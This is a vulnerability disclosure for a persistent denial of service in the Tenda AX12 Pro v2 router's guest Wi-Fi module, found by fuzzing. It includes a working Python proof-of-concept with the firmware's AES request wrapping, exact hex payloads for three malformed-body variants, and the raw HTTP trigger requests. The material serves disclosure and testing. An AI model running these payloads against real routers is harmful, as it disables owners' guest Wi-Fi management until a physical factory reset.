# Tenda AX12 Pro v2 - Persistent Denial of Service in wifiGuest Module via Improper Input Validation

### Information

Vendor: Tenda

Affected Product: AX12 Pro v2 (AX3000 dual-band Wi-Fi 6 router)

Affected Firmware Version: V16.03.49.44_cn (hardware version V2.0)

Vendor Homepage: https://www.tenda.com.cn/

Vendor Contact Information: Product Security Incident Response Team (PSIRT): productsecure@tenda.cn (PGP supported; official Product Security Advisory page: https://old.tendacn.com/page/securityadvisory)

![Vendor contact information](images/00_vendor_contact.png)

Affected Component: Authenticated HTTP management service (TCP/80), POST /;stok=<token>/goform/setModules?modules=wifiGuest and GET /;stok=<token>/goform/getModules?modules=wifiGuest

### Description

Tenda AX12 Pro v2 router firmware V16.03.49.44_cn (hardware version V2.0) contains an improper input validation vulnerability in the authenticated HTTP management interface for the wifiGuest configuration module. Insufficient validation of oversized values supplied to the wifiGuest.guestPwd parameter or malformed request body input submitted to the setModules endpoint leaves the wifiGuest module in a persistent failure state where subsequent guest Wi-Fi read and write operations continuously fail even though the root management interface remains reachable. Normal wifiGuest functionality does not recover across power cycles and requires a physical WPS/RESET factory reset to restore, allowing an authenticated attacker with access to the web management interface to cause a persistent denial of service affecting guest Wi-Fi management.

### Exploit Demo

**Prerequisites**
- Target: Tenda AX12 Pro v2, hardware version V2.0, firmware V16.03.49.44_cn, with the authenticated HTTP management service reachable on TCP/80.
- Valid administrator credentials for the web management interface.
- Direct network access to the web management interface for the PoC and the MSG requests.
- Physical access to the router WPS/RESET button is required for recovery, because a normal power cycle does not restore the wifiGuest module.

**Device identification**

![Tenda AX12 Pro v2 device label](images/01_device_label.jpg)

The device label identifies the Tenda AX12 Pro v2 (AX3000 dual-band Wi-Fi 6 router, hardware version V2.0). Serial numbers, MAC addresses, and configuration secrets are pixelated.

![Tenda AX12 Pro v2 firmware and hardware version](images/02_firmware_version.png)

The router web interface reports software version V16.03.49.44_cn and hardware version V2.0.

**Confirmed trigger surface**

| # | Trigger form | Confirmed payload | Confirmed impact |
|---|---|---|---|
| 1 | `wifiGuest.guestPwd` single-parameter JSON value in `POST /;stok=<token>/goform/setModules?modules=wifiGuest` | 1980 literal `A` characters; logical JSON body 2139 UTF-8 bytes; all other `wifiGuest` fields at baseline | HTTP 200 (35-byte body) while root HTTP remains reachable; after an 8-second power cycle the root HTTP endpoint and login remain reachable, but `wifiGuest` `setModules` and `getModules` fail with the connection closed (FIN); physical WPS/RESET is required. Reproduced in two controlled runs. |
| 2 | Malformed raw request body in `POST /;stok=<token>/goform/setModules?modules=wifiGuest` | 1087-byte raw body (1984 UTF-8 logical bytes) | HTTP 200 (35-byte body), root HTTP reachable through +15 s; after an 8-second power cycle the root HTTP endpoint and login remain reachable, but `wifiGuest` `setModules` and `getModules` fail with the connection closed (FIN); confirmed in controlled replay, with physical WPS/RESET required for recovery. |
| 3 | Malformed raw request body in `POST /;stok=<token>/goform/setModules?modules=wifiGuest` | 1651-byte raw body (3139 UTF-8 logical bytes) | HTTP 200 (35-byte body), root HTTP reachable through +15 s; after an 8-second power cycle the root HTTP endpoint and login remain reachable, but `wifiGuest` `setModules` and `getModules` fail with the connection closed (FIN); confirmed in controlled replay, with physical WPS/RESET required for recovery. |
| 4 | Malformed raw request body in `POST /;stok=<token>/goform/setModules?modules=wifiGuest` | 2391-byte raw body (2641 UTF-8 logical bytes) | HTTP 200 (35-byte body), root HTTP reachable through +15 s; after an 8-second power cycle the root HTTP endpoint and login remain reachable, but `wifiGuest` `setModules` and `getModules` fail with the connection closed (FIN); confirmed in controlled replay, with physical WPS/RESET required for recovery. |

The issue was identified by authenticated HTTP fuzzing of `setModules` and confirmed by controlled replay and manual reproduction. The malformed bodies are sent without JSON reserialization: the raw bytes are decoded as Latin-1 and encoded as UTF-8 by the request wrapper, producing the logical body lengths shown above. Each trigger changes only the stated field or raw body relative to the baseline; the `wifiGuest` baseline state was verified before every run through `getModules?modules=wifiGuest`.

**Malformed raw body payloads**

The exact raw body bytes for Variants 2–4 are listed below as hexadecimal strings. Variant 1 is constructed as compact JSON by the PoC.

Variant 2 (1087-byte raw body; SHA-256 `406ce6b1f9a1175491d8e6ccb4d8ff2e5a2e63fb8ef08ccb67383ecb8d34f1b8`):
```text
7b22776966694775657374223a7b226775657374456e223a747275652c22677565737453534944223a22222c226775657374535349445f3567223a22f8808081affc80808080b8fc80808081bafc80808080bdfc8080808194fc808080819ffc80808081b9c1b170f8808081bac191e080bbfe8080808080b7fe8080808080a0c0a4fc8080808193fe808080808198f08080a250c19ef08080b929c1b1fe808080808184e08188fc80808080ad5976c1894de080a5c0b7f08081bdf88080819afc80808080a9c0b4f8808081abe080b7f8808081a6c187e081b2f8808081bde080bef0808180f8808080a1fc80808080b2f880808199fe8080808081b8fe8080808080bdf08081aff8808081b9e080b5fc8080808188c1a0e080b6fc80808080aafc80808081b22073fe8080808081a5f08080a6e081a4f08081b7c1a7e080b7fc808080819a214cc19dc18bc0ad5cf8808080b4c0bef8808081a058f8808080bc60c193e080bee081ba4249fe8080808081b9f8808080abe080a2c187e08185fe8080808080bafe8080808080bdf08081b0fe808080808198f8808081bce0818bc182fe80808080819bc0bbfc80808080bbc0ade0818cfc8080808191fc80808080bcf88080819efc80808080a1f8808080a4f080819df8808081b6fe8080808081bbfc80808080acc19ffe808080808186fc808080819bfe808080808192f8808081a2c180c1b7e080b1f08081aee08185532a4ef8808081b8c0b0c18bf880808186f880808188fc8080808195e081b7e081b6f08081a7047afe8080808081a9f080818de081bb43c0ace081b7fe808080808190c0bac19ae081b6f8808080a76458fc80808081a92ef080819f5efc80808081a229e080ab72f080818af08081b2e0819ce0819de081bbc180f8808080b9fe80808080818af08081adfc80808081a5e081aff08081bc26e081b3fc8080808184fe8080808080a5fe808080808190c1bb55f08080a028c19f6ffc80808081a02ac18ffc80808080a5e080b2c0aac196e081b8c0b943f8808080ad69e08190fe808080808193c1acf0808185f08080b0c1a9c1a0c1adf08080a3fe8080808081ade080bbfe8080808080aafc80808081abc0a9fe808080808191c1bce0818ce08195e080b8e08180fc8080808182c187f880808183e0819af08081bcf08080bbf08081b1fc80808081abc197fe8080808080b0fe80808080819e66fc80808081a1fc80808080a2f8808080a9e080a9f08080b2e081acc1bcc0a4e081baf0808186fc8080808189fc80808081a4e081b0e0819d6ffe808080808190e08194f080819d77f880808185c0a0fe80808080818fc19efe8080808081bbf08080b5f08080b9fe8080808080a4f0808183c18e222c226775657374507764223a22706c616365686f6c646572222c22677565737456616c696454696d65223a223332373736222c22677565737455705370656564223a2230222c226775657374446f776e5370656564223a2230227d7d
```

Variant 3 (1651-byte raw body; SHA-256 `0a17cbcb3d11cecbb765063213f3cc166114f2fd0483c5347bdd3c51c9a15acf`):
```text
7b22776966694775657374223a7b226775657374456e223a747275652c22677565737453534944223a2254656e64615f564950222c226775657374535349445f3567223a22f080819cf08080b9e081aefc80808080b021e080aa6df8808081b93bf08081895af8808081b4e080bfc1acf8808081bbe080b4f08080b8fe808080808191f08080befc8080808185c1abf880808184f880808186c0a6fc8080808183e080a7fc80808081a9f0808198f8808081b4e0818ee0818c3d45f880808185f880808182f0808189f08080b6e080a4c18ef8808081aafc80808081abfc80808080b558fc808080819ec1b5222c226775657374507764223a22ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0ef83b0222c22677565737456616c696454696d65223a22f0808185f8808080ad41c0acf0808190c19dfe8080808081a9fe8080808080bbf8808081b9f08080b4fc80808080b253222c22677565737455705370656564223a22e080a0e080aafc8080808183fc80808080acfc808080818bf8808080a2fc80808080b8fc8080808189c19df08080bbf8808080ace081a3fe80808080819bc1b3fc80808080b0e080b1fc80808080b3f88080818dc19024c188e081b944e08189fe808080808196e081a9e080bdfe8080808080aafe80808080819be08188e081b1c187f08080ace08194f08081b3c185fc80808080abe08186e080b1f08081a75ae0819fc0b2fe8080808081b0e0818ef88080819efe808080808198f08081a301fe8080808080b1f8808081a3fe808080808180f8808081a7fc808080818a43fe808080808187fe808080808191e0819ee081b7e081b6c0a7e08186fc80808080affe808080808191fe8080808081a9f8808081a6e08197f8808080a0f8808081b9fc80808081aff08081b33ffc8080808183fe8080808081bce080aaf8808080bb78fc8080808189e080b9fc80808081afe081aafc808080819df080818de08183fc80808081a668fc80808081a6fc8080808192f080819fe081aee081b06cfe8080808081ac222c226775657374446f776e5370656564223a2230227d7d
```

Variant 4 (2391-byte raw body; SHA-256 `dae9e44ccf749b68bb6507e8e5cc3e7f182786b5ff0c5671b4e3b96148487917`):
```text
7b22776966694775657374223a7b226775657374456e223a747275652c22677565737453534944223a22efbbbf4141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141222c226775657374535349445f3567223a2254656e64615f5649505f3547222c226775657374507764223a22e081b8fc80808081b4e080bdc1acc1aafe8080808080aff88080819ef8808081b3e08186c18bfc80808080adf08081b607f8808081bbfe808080808185f8808080b7fe808080808189fc80808081affc80808081acc1bbe08186f0808180fe80808080819dc1acc191f08081affe8080808080bffe80808080819ff08080adfc80808080b6c1a0f08080a8f08081a252c1bdfc80808081b4fe8080808080a9f080818df0808185fe8080808080b268e081adfc80808081aa46f8808081a2fc80808080b6f88080818d407dfe8080808081b6fc80808080a44dfc80808080a6e08188f08080b3fc808080818f3e2efe8080808081927bfc80808081a7f8808080b9222c22677565737456616c696454696d65223a2238222c22677565737455705370656564223a223030303030303030303030303030303030303030303030303030303030303030303030303030303030303030303030303030222c226775657374446f776e5370656564223a223635353436227d7d
```

**Screenshot evidence map:** Variant 1 (oversized `wifiGuest.guestPwd`) → [03_poc_terminal_case1.png](images/03_poc_terminal_case1.png), [04_device_state_browser_case1.png](images/04_device_state_browser_case1.png). Variants 2–4 (malformed raw bodies) reproduced the same module failure in controlled replay; no separate manual screenshots were captured for those variants.

**Reproduction procedure**
1. Restore the router to a clean baseline and verify that `GET /` returns HTTP 302 and login succeeds.
2. Authenticate to the router management interface with `POST /login/Auth` and retain the returned `stok`, `sign`, and session cookie.
3. Verify the clean `wifiGuest` baseline through `getModules?modules=wifiGuest` (expect the baseline `guestEn`, `guestSSID`, `guestSSID_5g`, `guestPwd`, `guestValidTime`, `guestUpSpeed`, and `guestDownSpeed` values) and a benign `setModules` request.
4. For the representative PoC, send `wifiGuest.guestPwd` set to 1980 `A` characters and all other fields at baseline (see MSG and PoC). For Variants 2–4, send the exact raw body bytes listed above through the same AES request wrapper.
5. Observe HTTP 200 (35-byte body) for the trigger while root HTTP remains reachable at +0.3, +1, +2, +4, +8, and +15 seconds.
6. Power-cycle the router (off for 8 seconds, then on) and wait for boot. Observe that `GET /` still returns HTTP 302 and login succeeds, but `POST setModules?modules=wifiGuest` and `GET getModules?modules=wifiGuest` fail immediately with the connection closed (FIN / `ConnectionError`); the Guest Wi-Fi page in the web management UI remains loading and does not render.
7. Hold the hardware WPS/RESET button to restore factory defaults, then reconfigure the router.

**Verification and controls**
- Variant 1 (`wifiGuest.guestPwd` = 1980 `A`): reproduced in two controlled runs. The trigger returned HTTP 200 (35-byte body) in 1.091 s in a controlled run and 1.15 s in the manual reproduction below; root HTTP remained reachable at +0.3, +1, +2, +4, +8, and +15 s. After an 8-second power cycle, `POST setModules?modules=wifiGuest` failed with FIN on both recovery attempts and `GET getModules?modules=wifiGuest` also failed with FIN, while root HTTP and login remained reachable.
- Variants 2–4 (malformed raw bodies): trigger responses returned HTTP 200 (35-byte body) in 0.024 s (1087 bytes), 0.028 s (1651 bytes), and 0.032 s (2391 bytes); root HTTP remained reachable at all six post-trigger samples (+0.3 to +15 s). After an 8-second power cycle, both `setModules` recovery attempts and the `getModules` read failed with FIN in each run.
- Persistence: the root HTTP path and login remain reachable after the power cycle, but the `wifiGuest` module remains unusable and the Guest Wi-Fi management page does not load. A normal 8-second power cycle was insufficient in every run; only a physical WPS/RESET restored the module.
- Controls: other tested `wifiGuest.guestPwd` values (empty string, 512 `A` characters, `PLACEHOLDER`, and 4096 `B` characters) returned HTTP 200, remained reachable, and recovered cleanly after the power cycle. Malformed raw bodies of 523 and 3922 bytes also returned HTTP 200, remained reachable, and recovered cleanly. Baseline requests returned normal HTTP responses and the clean `wifiGuest` state read back correctly.
- Scope: exploitation requires valid administrator credentials for the web management interface.

**Manual reproduction evidence**

The captures and output excerpt below are from the actual human-run reproduction documented for this report; no screenshot or log content is synthesized. Local shell paths, private addresses, and session tokens are redacted.

Observed terminal output (excerpt from the manual reproduction record):
```text
[1/8] Checking pre-trigger health...
[Health] before trigger: HTTP 302 (reachable)
[2/8] Logged in; received session token and AES signing key
[3/8] Verifying clean wifiGuest baseline...
[Baseline] seed setModules: HTTP 200, 35 bytes
[Baseline] GET wifiGuest: HTTP 200 {"guestEn":true,"guestSSID":"Tenda_VIP","guestSSID_5g":"Tenda_VIP_5G","guestPwd":"placeholder","guestValidTime":"8","guestUpSpeed":"0","guestDownSpeed":"0"}
[4/8] >>> TRIGGER (guestpwd): POST /;stok=<STOK>/goform/setModules?modules=wifiGuest with wifiGuest.guestPwd = 1980 A characters (logical body 2139 UTF-8 bytes) <<<
[4/8] Response: HTTP 200, 35 bytes after 1.15 s
[5/8] Post-trigger root health checks...
[Health] +0.3 s after trigger: HTTP 302 (reachable)
[Health] +1.0 s after trigger: HTTP 302 (reachable)
[Health] +2.0 s after trigger: HTTP 302 (reachable)
[Health] +4.0 s after trigger: HTTP 302 (reachable)
[Health] +8.0 s after trigger: HTTP 302 (reachable)
[Health] +15.0 s after trigger: HTTP 302 (reachable)
[6/8] Trigger health sequence finished.
[7/8] Root GET after power cycle: HTTP 302 (235 bytes) - reachable
[7/8] Login succeeded on attempt 1
[8/8] Persistent wifiGuest module verification after power cycle:
[8/8] POST seed setModules attempt 1/2: ConnectionError: connection closed by device (FIN/reset-like)
[8/8] POST seed setModules attempt 2/2: ConnectionError: connection closed by device (FIN/reset-like)
[8/8] GET wifiGuest: ConnectionError: connection closed by device (FIN/reset-like)
[RESULT] Persistent wifiGuest module failure confirmed after 8-second power cycle.
[RESULT] Root HTTP and login remain reachable, but wifiGuest setModules/getModules fail with the connection closed (FIN/ConnectionError).
[RESULT] Physical WPS/RESET is required to restore the wifiGuest module.
```

![Manual reproduction terminal output for oversized wifiGuest.guestPwd](images/03_poc_terminal_case1.png)

*Manual PoC terminal output: the 1980-character `wifiGuest.guestPwd` request returns HTTP 200 with a 35-byte body after 1.15 seconds; root HTTP remains reachable at +0.3 through +15 s. After an 8-second power cycle, root HTTP and login still succeed, but both `setModules` recovery attempts and `getModules?modules=wifiGuest` fail with the connection closed (FIN/ConnectionError).*

![Guest Wi-Fi page remains loading after persistent wifiGuest module failure](images/04_device_state_browser_case1.png)

*After the power cycle the Tenda web management UI remains reachable, but the Guest Wi-Fi page remains loading and does not render because the wifiGuest module is in persistent failure.*

### POC

The following standalone Python 3 PoC reproduces the representative trigger (Variant 1: oversized `wifiGuest.guestPwd`). It requires `requests` and `pycryptodome`. Replace the placeholder target and credentials at the top of the script before execution. The malformed raw variants use the exact body bytes listed under **Exploit Demo**.

```python
#!/usr/bin/env python3
"""Tenda AX12 Pro v2 oversized wifiGuest.guestPwd persistent-failure PoC.

Authorized testing only. Replace the placeholder target and credential values before execution.
"""
import base64
import hashlib
import json
import time
import urllib.parse

import requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

TARGET_IP = "192.0.2.10"  # replace with the authorized router IP
TARGET_PORT = 80
USERNAME = "<USERNAME>"  # replace with the web-management username
PASSWORD = "<PASSWORD>"  # replace with the web-management password
REQUEST_INTERVAL = 1.0
AES_IV = b"EU5H62G9ICGRNI43"

BASELINE_BODY = '{"wifiGuest":{"guestEn":true,"guestSSID":"Tenda_VIP","guestSSID_5g":"Tenda_VIP_5G","guestPwd":"placeholder","guestValidTime":"8","guestUpSpeed":"0","guestDownSpeed":"0"}}'
TRIGGER_BODY = json.dumps({
    "wifiGuest": {
        "guestEn": True,
        "guestSSID": "Tenda_VIP",
        "guestSSID_5g": "Tenda_VIP_5G",
        "guestPwd": "A" * 1980,
        "guestValidTime": "8",
        "guestUpSpeed": "0",
        "guestDownSpeed": "0",
    }
}, separators=(",", ":"))
assert len(TRIGGER_BODY.encode("utf-8")) == 2139


def login():
    session = requests.Session()
    payload = json.dumps({
        "userName": USERNAME,
        "password": hashlib.md5(PASSWORD.encode("utf-8")).hexdigest().upper(),
    }, separators=(",", ":"))
    response = session.post(
        f"http://{TARGET_IP}:{TARGET_PORT}/login/Auth",
        data=payload,
        headers={"Content-Type": "application/json; charset=UTF-8"},
        timeout=5,
    )
    data = response.json()
    if data.get("errCode") not in (0, "0"):
        raise RuntimeError(f"login rejected: errCode={data.get('errCode')}")
    return session, urllib.parse.unquote(str(data["stok"])), str(data["sign"])


def wrap_body(sign, plaintext):
    cipher = AES.new(sign.encode("utf-8"), AES.MODE_CBC, AES_IV)
    encrypted = cipher.encrypt(pad(plaintext.encode("utf-8"), AES.block_size))
    return json.dumps({"data": base64.b64encode(encrypted).decode("ascii")}, separators=(",", ":"))


def health(label):
    try:
        response = requests.get(f"http://{TARGET_IP}:{TARGET_PORT}/", timeout=2, allow_redirects=False)
        reachable = response.status_code in (200, 301, 302, 401, 403)
        print(f"[Health] {label}: HTTP {response.status_code} ({'reachable' if reachable else 'unavailable'})")
        return reachable
    except requests.RequestException as exc:
        print(f"[Health] {label}: {type(exc).__name__} (unavailable)")
        return False


def main():
    print("[1/5] Checking pre-trigger health...")
    if not health("before trigger"):
        return
    session, stok, sign = login()
    print("[2/5] Logged in; received session token and AES signing key")
    time.sleep(REQUEST_INTERVAL)

    url = f"http://{TARGET_IP}:{TARGET_PORT}/;stok={stok}/goform/setModules?modules=wifiGuest"
    headers = {
        "Connection": "keep-alive",
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36",
        "Accept": "application/json, text/plain, */*",
        "Content-Type": "application/json; charset=UTF-8",
        "Referer": f"http://{TARGET_IP}/index.html",
    }

    print("[3/5] Sending benign wifiGuest baseline request...")
    baseline = session.post(url, data=wrap_body(sign, BASELINE_BODY), headers=headers, timeout=(3.05, 25))
    print(f"[3/5] Baseline response: HTTP {baseline.status_code}, {len(baseline.content)} bytes")
    time.sleep(REQUEST_INTERVAL)

    print("[4/5] >>> TRIGGER: POST /;stok=<STOK>/goform/setModules?modules=wifiGuest with wifiGuest.guestPwd = 1980 A characters (logical body 2139 UTF-8 bytes) <<<")
    started = time.time()
    try:
        response = session.post(url, data=wrap_body(sign, TRIGGER_BODY), headers=headers, timeout=(3.05, 25))
        print(f"[4/5] Response: HTTP {response.status_code}, {len(response.content)} bytes after {time.time() - started:.2f} s")
    except requests.RequestException as exc:
        print(f"[4/5] Trigger request ended with {type(exc).__name__} after {time.time() - started:.2f} s")

    print("[5/5] Post-trigger root health checks...")
    health_start = time.time()
    for delay in (0.3, 1.0, 2.0, 4.0, 8.0, 15.0):
        wait = delay - (time.time() - health_start)
        if wait > 0:
            time.sleep(wait)
        health(f"+{delay:.1f} s after trigger")


if __name__ == "__main__":
    main()
    print("[INFO] Power-cycle the router, then repeat POST setModules?modules=wifiGuest and GET getModules?modules=wifiGuest.")
    print("[INFO] If those wifiGuest requests fail with FIN/ConnectionError while root/login still work, hold WPS/RESET.")
```

### MSG

The placeholder sequences `<STOK>`, `<SIGN>`, `<COOKIE>`, `<USERNAME>`, `<PASSWORD>`, `<TARGET_IP>` replace dynamic or private values. For authenticated POST requests the firmware expects the logical JSON body to be AES-128-CBC/PKCS7 encrypted with the per-session `sign` key and sent as `{"data":"<base64>"}`; the PoC implements this wrapping. Angle-bracket placeholders are not sent literally.

Precondition - authenticate and obtain the session token, sign key, and session cookie (not the trigger):
```http
POST /login/Auth HTTP/1.1
Host: <TARGET_IP>
Content-Type: application/json; charset=UTF-8
Content-Length: <LOGIN_BODY_LENGTH>

{"userName":"<USERNAME>","password":"<UPPERCASE_MD5(PASSWORD)>"}
```

The response is HTTP 200 JSON containing `stok=<STOK>`, `sign=<SIGN>`, and `Set-Cookie: <COOKIE>`.

>>> TRIGGER REQUEST (Variant 1) <<<
```http
POST /;stok=<STOK>/goform/setModules?modules=wifiGuest HTTP/1.1
Host: <TARGET_IP>
Connection: keep-alive
Content-Length: 2871
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Accept: application/json, text/plain, */*
Content-Type: application/json; charset=UTF-8
Referer: http://<TARGET_IP>/index.html
Cookie: <COOKIE>

{"data":"<BASE64(AES-128-CBC-PKCS7(LOGICAL_BODY, key=<SIGN>, IV=EU5H62G9ICGRNI43))>"}
```

The logical body contains the baseline `wifiGuest` fields except `guestPwd`, which is 1980 literal `A` characters (2139 UTF-8 bytes):
```json
{"wifiGuest":{"guestEn":true,"guestSSID":"Tenda_VIP","guestSSID_5g":"Tenda_VIP_5G","guestPwd":"<1980 literal A characters>","guestValidTime":"8","guestUpSpeed":"0","guestDownSpeed":"0"}}
```

For Variants 2–4, replace the logical body with the raw bytes decoded as Latin-1 and encoded as UTF-8 by the wrapper (no JSON reserialization). The exact raw bytes are listed as hexadecimal in **Exploit Demo**; their raw lengths are 1087, 1651, and 2391 bytes, and the resulting UTF-8 logical lengths are 1984, 3139, and 2641 bytes respectively. With the same 16-byte AES block padding, the encrypted outer request JSON bodies have lengths 2679, 4215, and 3555 bytes respectively.

### Credit

```text
CRFuzzer
```
